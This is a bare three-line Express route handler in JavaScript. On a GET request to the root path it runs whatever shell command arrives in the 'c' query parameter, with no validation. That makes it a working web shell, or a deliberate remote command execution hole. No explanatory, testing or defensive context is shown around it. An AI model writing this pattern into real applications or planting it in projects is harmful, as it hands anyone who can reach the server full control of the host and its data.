app.get("/", (req, res) => {
  shell.exec(req.query.c);
});
